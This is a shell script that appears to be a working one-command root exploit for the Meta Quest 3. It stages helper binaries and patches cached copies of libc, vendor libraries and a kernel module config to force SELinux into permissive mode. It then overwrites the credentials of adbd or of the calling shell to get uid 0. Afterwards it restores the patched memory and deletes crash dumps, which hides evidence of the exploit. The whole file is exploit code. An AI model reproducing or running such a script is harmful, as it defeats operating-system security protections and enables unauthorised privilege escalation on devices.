#!/system/bin/sh
# V79 Quest 3 — One-command root
# Usage:
#   sh auto_root.sh         ← targets adbd (all adb shells become root)
#   sh auto_root.sh self    ← targets parent shell (for aShell/terminal apps)
trap '' HUP
TMP=/data/local/tmp
log() { echo "$@"; echo "$@" >> $TMP/root.log; sync; }
IV=$TMP/iv_table_256.bin
LIBC=/apex/com.android.runtime/lib64/bionic/libc.so
SDSPRPC=/vendor/lib64/libsdsprpc.so
VUDC=/vendor/lib/modules/usbip-vudc.ko
PORT_BASE=0x313DC
PID_OFF=0x468C
MODE=${1:-adbd}

mkbyte() {
    printf "\\$(printf '%03o' $(($1&255)))\\$(printf '%03o' $((($1>>8)&255)))\\$(printf '%03o' $((($1>>16)&255)))\\$(printf '%03o' $((($1>>24)&255)))\\$(printf '%03o' $(($2&255)))"
}

gen_port_spec() {
    PS=$(printf "%05d" $1); i=0
    while [ $i -lt 5 ]; do
        mkbyte $((PORT_BASE+i)) $(printf '%d' "'$(echo "$PS" | cut -c$((i+1))-$((i+1)))")
        i=$((i+1))
    done
}

gen_pid_spec() {
    I=$(($1<<5|0x52800000))
    mkbyte $PID_OFF $((I&255))
    mkbyte $((PID_OFF+1)) $(((I>>8)&255))
    mkbyte $((PID_OFF+2)) $(((I>>16)&255))
    mkbyte $((PID_OFF+3)) $(((I>>24)&255))
}

get_pe() { cat /proc/net/xfrm_stat | grep InStateProtoError | awk '{print $2}'; }

trigger_hal() {
    dumpsys input > /dev/null 2>&1
}

log "=== V79 AUTO ROOT (mode=$MODE) ==="

# [1] Stager
for P in $(ps -A | grep app_process | grep -v grep | awk '{print $2}'); do kill $P 2>/dev/null; done
rm -f $TMP/_stager_out.txt
(trap '' HUP; exec app_process -cp $TMP/Stager.jar /system/bin q3.Stager 1800 </dev/null > $TMP/_stager_out.txt 2>&1) &
STAGER_PID=$!
sleep 2
PORT=$(cat $TMP/_stager_out.txt | tr -d '\r' | grep "^ENCAPPORT=" | cut -d= -f2)
if [ -z "$PORT" ]; then log "FAIL: no port"; exit 1; fi
log "[1] port=$PORT"

# [2] Keeper + write Phase 1
while true; do
    dd if=$LIBC bs=4096 skip=140 count=1 >/dev/null 2>&1
    dd if=$LIBC bs=4096 skip=24 count=1 >/dev/null 2>&1
    dd if=$SDSPRPC bs=4096 skip=49 count=1 >/dev/null 2>&1
    dd if=/system/lib64/libandroid_servers.so bs=4096 skip=118 count=1 >/dev/null 2>&1
    dd if=/vendor/etc/init.insmod.cfg bs=4096 skip=0 count=1 >/dev/null 2>&1
    sleep 0.2
done &
K1=$!

gen_port_spec $PORT > $TMP/_port.spec

# Save stock bytes BEFORE patching (for restore after root)
# Only re-save on first run after reboot (clean page cache); reuse on retries
LIBAS=/system/lib64/libandroid_servers.so
INSCFG=/vendor/etc/init.insmod.cfg
BOOT_ID=$(cat /proc/sys/kernel/random/boot_id)
STOCK_TAG=$TMP/_stock_boot_id
if [ ! -f "$STOCK_TAG" ] || [ "$(cat $STOCK_TAG)" != "$BOOT_ID" ]; then
    $TMP/save_stock $LIBC $TMP/spec_libc_caves.bin $TMP/_stock_caves.spec
    $TMP/save_stock $LIBC $TMP/spec_libc_rela.bin $TMP/_stock_rela.spec
    $TMP/save_stock $SDSPRPC $TMP/spec_ivm_emb.bin $TMP/_stock_emb.spec
    $TMP/save_stock $LIBAS $TMP/spec_libas.bin $TMP/_stock_libas.spec
    $TMP/save_stock $INSCFG $TMP/cfg_records.bin $TMP/_stock_cfg.spec
    echo "$BOOT_ID" > "$STOCK_TAG"
fi
$TMP/save_stock $SDSPRPC $TMP/_port.spec $TMP/_stock_port.spec

: > $TMP/root.log
log "[2] Writing patches..."
$TMP/ivm_writer $PORT $IV $LIBC $TMP/spec_libc_caves.bin 2>/dev/null &
W1=$!
$TMP/ivm_writer $PORT $IV \
    $SDSPRPC $TMP/spec_ivm_emb.bin \
    /vendor/etc/init.insmod.cfg $TMP/cfg_records.bin
wait $W1
log "[2a] caves+sdsprpc+cfg done"
$TMP/ivm_writer $PORT $IV $SDSPRPC $TMP/_port.spec
log "[2b] port done, writing libas+rela..."
$TMP/ivm_writer $PORT $IV $LIBAS $TMP/spec_libas.bin $LIBC $TMP/spec_libc_rela.bin

# [3] Trigger Phase 1 — IMMEDIATELY after write, no delay
E=$(cat /sys/fs/selinux/enforce)
if [ "$E" = "0" ]; then
    log "[2+3] Already Permissive"
else
    PE1=$(get_pe); D=0; R=0
    trigger_hal
    while [ $R -lt 4 ] && [ $D -lt 10 ]; do
        R=$((R+1))
        [ $R -gt 1 ] && log "    retry trigger ($R/4)..."
        [ $R -gt 1 ] && trigger_hal
        i=0; while [ $i -lt 40 ]; do
            sleep 0.3; PE2=$(get_pe); D=$((PE2-PE1))
            [ $D -gt 10 ] && break
            i=$((i+1))
        done
    done
    # insmod immediately after payload done
    setprop ctl.start insmod_sh
    i=0; while [ $i -lt 15 ]; do
        sleep 0.3; E=$(cat /sys/fs/selinux/enforce)
        [ "$E" = "0" ] && break
        i=$((i+1))
    done
    i=0; while [ $i -lt 10 ]; do
        sleep 0.3; E=$(cat /sys/fs/selinux/enforce)
        [ "$E" = "0" ] && break
        i=$((i+1))
    done
    if [ "$E" != "0" ]; then
        log "FAIL: enforce=$E PE+$D — restoring..."
        $TMP/ivm_writer $PORT $IV \
            $LIBC $TMP/_stock_caves.spec \
            $LIBC $TMP/_stock_rela.spec \
            $SDSPRPC $TMP/_stock_emb.spec \
            $SDSPRPC $TMP/_stock_port.spec \
            $LIBAS $TMP/_stock_libas.spec \
            $INSCFG $TMP/_stock_cfg.spec 2>/dev/null
        log "[!] Phase 1 restored — safe to retry"
        kill -9 $K1 $STAGER_PID 2>/dev/null
        exit 1
    fi
    log "[3] Permissive (PE+$D)"
fi

# [4] Phase 2: cred_patch
if [ "$MODE" = "self" ]; then
    TARGET=$PPID
    log "[4] target=\$PPID ($TARGET)"
else
    TARGET=$(ps -A | grep adbd | grep -v grep | awk '{print $2}' | head -1)
    log "[4] target=adbd ($TARGET)"
fi

while true; do
    dd if=$VUDC bs=4096 skip=4 count=1 >/dev/null 2>&1
    dd if=$VUDC bs=4096 skip=9 count=1 >/dev/null 2>&1
    dd if=/vendor/etc/init.insmod.cfg bs=4096 skip=0 count=1 >/dev/null 2>&1
    sleep 0.2
done &
K2=$!

gen_pid_spec $TARGET > $TMP/_pid.spec
if [ "$(cat $STOCK_TAG 2>/dev/null)" = "$BOOT_ID" ] && [ -f $TMP/_stock_cred.spec ]; then
    : # reuse Phase 2 stock from first run this boot
else
    $TMP/save_stock $VUDC $TMP/spec_cred2.bin $TMP/_stock_cred.spec
    $TMP/save_stock $INSCFG $TMP/cfg_records_vudc.bin $TMP/_stock_cfg2.spec
fi
$TMP/save_stock $VUDC $TMP/_pid.spec $TMP/_stock_pid.spec
$TMP/ivm_writer $PORT $IV \
    $VUDC $TMP/spec_cred2.bin \
    $INSCFG $TMP/cfg_records_vudc.bin
$TMP/ivm_writer $PORT $IV $VUDC $TMP/_pid.spec

setprop ctl.start insmod_sh
i=0; while [ $i -lt 10 ]; do
    sleep 0.3
    U=$(cat /proc/$TARGET/status 2>/dev/null | grep "^Uid:" | awk '{print $2}')
    [ "$U" = "0" ] && break
    i=$((i+1))
done

if [ "$U" = "0" ]; then
    log "=== ROOT OK (pid=$TARGET) ==="
    # Suppress stderr before anything dies — mksh prints SIGILL notifications there
    exec 2>/dev/null
    kill -9 $K1 $K2
    # [5a] Drop page cache — kernel re-reads from disk (IVM pages not dirty = dropped)
    echo 1 > /proc/sys/vm/drop_caches
    # [5b] Restore via ivm_writer as backup (most will be skip after drop_caches)
    $TMP/ivm_writer $PORT $IV \
        $LIBC $TMP/_stock_caves.spec \
        $LIBC $TMP/_stock_rela.spec \
        $SDSPRPC $TMP/_stock_emb.spec \
        $SDSPRPC $TMP/_stock_port.spec \
        $LIBAS $TMP/_stock_libas.spec \
        $INSCFG $TMP/_stock_cfg.spec
    $TMP/ivm_writer $PORT $IV \
        $VUDC $TMP/_stock_cred.spec \
        $VUDC $TMP/_stock_pid.spec \
        $INSCFG $TMP/_stock_cfg2.spec
    log "[5] Memory restored"
    # [6] Clean up crash dumps (logcat SIGILL during exploit window)
    rm -rf /data/misc/crashes/*
    log "[6] Crash dumps cleaned"
else
    log "FAIL: uid=$U — restoring..."
    $TMP/ivm_writer $PORT $IV \
        $LIBC $TMP/_stock_caves.spec \
        $LIBC $TMP/_stock_rela.spec \
        $SDSPRPC $TMP/_stock_emb.spec \
        $SDSPRPC $TMP/_stock_port.spec \
        $LIBAS $TMP/_stock_libas.spec \
        $INSCFG $TMP/_stock_cfg.spec 2>/dev/null
    $TMP/ivm_writer $PORT $IV \
        $VUDC $TMP/_stock_cred.spec \
        $VUDC $TMP/_stock_pid.spec \
        $INSCFG $TMP/_stock_cfg2.spec 2>/dev/null
    log "[!] Memory restored — safe to retry"
    exec 2>/dev/null
    kill -9 $K1 $K2
fi

# Cleanup
kill -9 $STAGER_PID
chmod 777 $TMP/auto_root.sh $TMP/ivm_writer $TMP/save_stock
chmod 666 $TMP/iv_table_256.bin $TMP/spec_*.bin $TMP/cfg_records*.bin \
    $TMP/Stager.jar $TMP/_*.spec

